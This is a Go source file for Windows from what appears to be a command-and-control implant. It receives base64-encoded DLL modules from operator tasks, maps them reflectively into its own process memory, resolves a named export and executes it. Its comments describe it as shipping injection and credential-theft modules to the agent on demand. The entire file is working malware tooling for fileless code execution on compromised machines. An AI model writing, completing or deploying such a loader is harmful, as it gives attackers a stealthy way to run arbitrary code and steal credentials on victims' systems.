//go:build windows
// +build windows

package main

import (
	"encoding/base64"
	"errors"
	"fmt"
	"strings"
	"syscall"
	"unsafe"
)

// handleExecModule maps an operator-approved PE module inside the agent's own
// process and invokes one of its exports. Command is "export|args"; the module
// image arrives already base64-decoded from the task data field (the shared
// task decrypt path produces plain base64 text; we decode here).
//
// This is the runtime on-demand half of the payload factory: a small agent
// build can carry only this stub, while capabilities (injection, credential
// modules, custom operators) ship from data/modules on demand.
func handleExecModule(task Task, res *TaskResult) {
	raw := strings.TrimSpace(task.Data)
	if raw == "" {
		res.Error = "exec_module: task data is empty (no module attached)"
		return
	}
	img, err := base64.StdEncoding.DecodeString(raw)
	if err != nil || len(img) == 0 {
		res.Error = "exec_module: module image is not valid base64"
		return
	}
	parts := strings.SplitN(task.Command, "|", 2)
	export := strings.TrimSpace(parts[0])
	args := ""
	if len(parts) > 1 {
		args = parts[1]
	}
	if export == "" {
		res.Error = "exec_module: export name is empty"
		return
	}
	out, err := execModuleInMemory(img, export, args)
	if err != nil {
		res.Error = err.Error()
		return
	}
	res.Output = out
}

// reflectDLLWithExport maps the DLL via the existing reflective loader and
// returns the base address plus the absolute call target of the requested
// export. Exports are resolved from the in-memory image (its export directory
// is already mapped), rejecting forwarders.
func reflectDLLWithExport(img []byte, export string) (base uintptr, target uintptr, err error) {
	if len(img) < 64 {
		return 0, 0, errors.New("exec_module: module image is too small")
	}
	base, err = reflectDLL(img)
	if err != nil {
		return 0, 0, fmt.Errorf("exec_module: reflective map failed: %w", err)
	}
	rva, err := exportRVAInMappedImage(base, export)
	if err != nil {
		return base, 0, fmt.Errorf("exec_module: resolve export: %w", err)
	}
	if rva == 0 {
		return base, 0, fmt.Errorf("exec_module: export %q resolved to null", export)
	}
	return base, base + uintptr(rva), nil
}

// exportRVAInMappedImage walks the export directory of a PE that has already
// been mapped at imageBase. Unlike FindExportRVA (which works on file bytes),
// this reads the mapped virtual layout directly.
func exportRVAInMappedImage(imageBase uintptr, name string) (uint32, error) {
	if imageBase == 0 {
		return 0, errors.New("null image base")
	}
	dos := (*imageDOSHeader)(unsafe.Pointer(imageBase))
	if dos.eMagic != 0x5A4D {
		return 0, errors.New("mapped image has no MZ header")
	}
	nt := imageBase + uintptr(dos.eLfanew)
	sig := *(*uint32)(unsafe.Pointer(nt))
	if sig != 0x00004550 {
		return 0, errors.New("mapped image has no PE header")
	}
	coff := nt + 4 + 20
	numSections := *(*uint16)(unsafe.Pointer(coff))
	optSize := *(*uint16)(unsafe.Pointer(coff + 16))
	optional := nt + 24
	magic := *(*uint16)(unsafe.Pointer(optional))
	_ = numSections
	_ = optSize
	var exportDir imageDataDirectory
	if magic == 0x20B {
		oh := (*imageOptionalHeader64)(unsafe.Pointer(optional))
		exportDir = oh.dataDirectory[0]
	} else if magic == 0x10B {
		oh := (*imageOptionalHeader32)(unsafe.Pointer(optional))
		exportDir = oh.dataDirectory[0]
	} else {
		return 0, errors.New("mapped image has an unknown optional header magic")
	}
	if exportDir.virtualAddress == 0 || exportDir.size == 0 {
		return 0, errors.New("mapped image exposes no exports")
	}
	dir := imageBase + uintptr(exportDir.virtualAddress)
	numberOfNames := *(*uint32)(unsafe.Pointer(dir + 24))
	numberOfFunctions := *(*uint32)(unsafe.Pointer(dir + 20))
	addressOfFunctions := *(*uint32)(unsafe.Pointer(dir + 28))
	addressOfNames := *(*uint32)(unsafe.Pointer(dir + 32))
	addressOfNameOrdinals := *(*uint32)(unsafe.Pointer(dir + 36))
	if numberOfNames == 0 || numberOfFunctions == 0 {
		return 0, errors.New("mapped image export table is empty")
	}
	if numberOfNames > 65536 || numberOfFunctions > 1<<20 {
		return 0, errors.New("mapped image export table is implausibly large")
	}
	var matchedOrdinal uint16
	found := false
	for i := uint32(0); i < numberOfNames; i++ {
		nameRVA := *(*uint32)(unsafe.Pointer(imageBase + uintptr(addressOfNames) + uintptr(i)*4))
		namePtr := imageBase + uintptr(nameRVA)
		// Bound the name scan to 512 bytes so a malformed table cannot walk
		// arbitrary memory.
		buf := make([]byte, 0, 64)
		for j := 0; j < 512; j++ {
			b := *(*byte)(unsafe.Pointer(namePtr + uintptr(j)))
			if b == 0 {
				break
			}
			buf = append(buf, b)
		}
		if string(buf) == name {
			matchedOrdinal = *(*uint16)(unsafe.Pointer(imageBase + uintptr(addressOfNameOrdinals) + uintptr(i)*2))
			found = true
			break
		}
	}
	if !found {
		return 0, fmt.Errorf("export %q not found", name)
	}
	if uint32(matchedOrdinal) >= numberOfFunctions {
		return 0, fmt.Errorf("export %q has an out-of-range ordinal", name)
	}
	funcRVA := *(*uint32)(unsafe.Pointer(imageBase + uintptr(addressOfFunctions) + uintptr(matchedOrdinal)*4))
	// Forwarded exports point inside the export directory itself; refuse them
	// because calling a forwarder string as code would execute data.
	if funcRVA >= exportDir.virtualAddress && funcRVA < exportDir.virtualAddress+exportDir.size {
		return 0, fmt.Errorf("export %q is forwarded and cannot be called directly", name)
	}
	return funcRVA, nil
}

// execModuleInMemory maps the module and invokes the export. The export is
// called as a Win32 DllMain-style entry: hinstDLL = mapped base, fdwReason =
// DLL_PROCESS_ATTACH(1), lpvReserved = pointer to a NUL-terminated copy of
// args (or 0 when empty). Modules that export Run(void) or a command-style
// entry are expected to ignore the extra registers; the stdcall/cdecl ABI on
// x64 passes all three in registers safely.
func execModuleInMemory(img []byte, export, args string) (string, error) {
	hostArch, hostIs64 := hostModuleArch()
	if err := validateModuleImageForHost(img, export, hostArch, hostIs64); err != nil {
		return "", err
	}
	base, target, err := reflectDLLWithExport(img, export)
	if err != nil {
		return "", err
	}
	if target == 0 {
		return "", errors.New("exec_module: export target is null")
	}
	var argsPtr uintptr
	var argBuf []byte
	if args != "" {
		argBuf = append([]byte(args), 0)
		argsPtr = uintptr(unsafe.Pointer(&argBuf[0]))
	}
	ret, _, callErr := syscall.SyscallN(target, base, 1, argsPtr)
	out := fmt.Sprintf("exec_module: loaded module at 0x%X, called %s (arg bytes=%d) -> return 0x%X",
		base, export, len(args), ret)
	if callErr != 0 && callErr != syscall.Errno(0) {
		// A non-zero errno is informational here: many Win32-style entry
		// points return an application code rather than an errno.
		out += " (last-error " + callErr.Error() + ")"
	}
	return out, nil
}
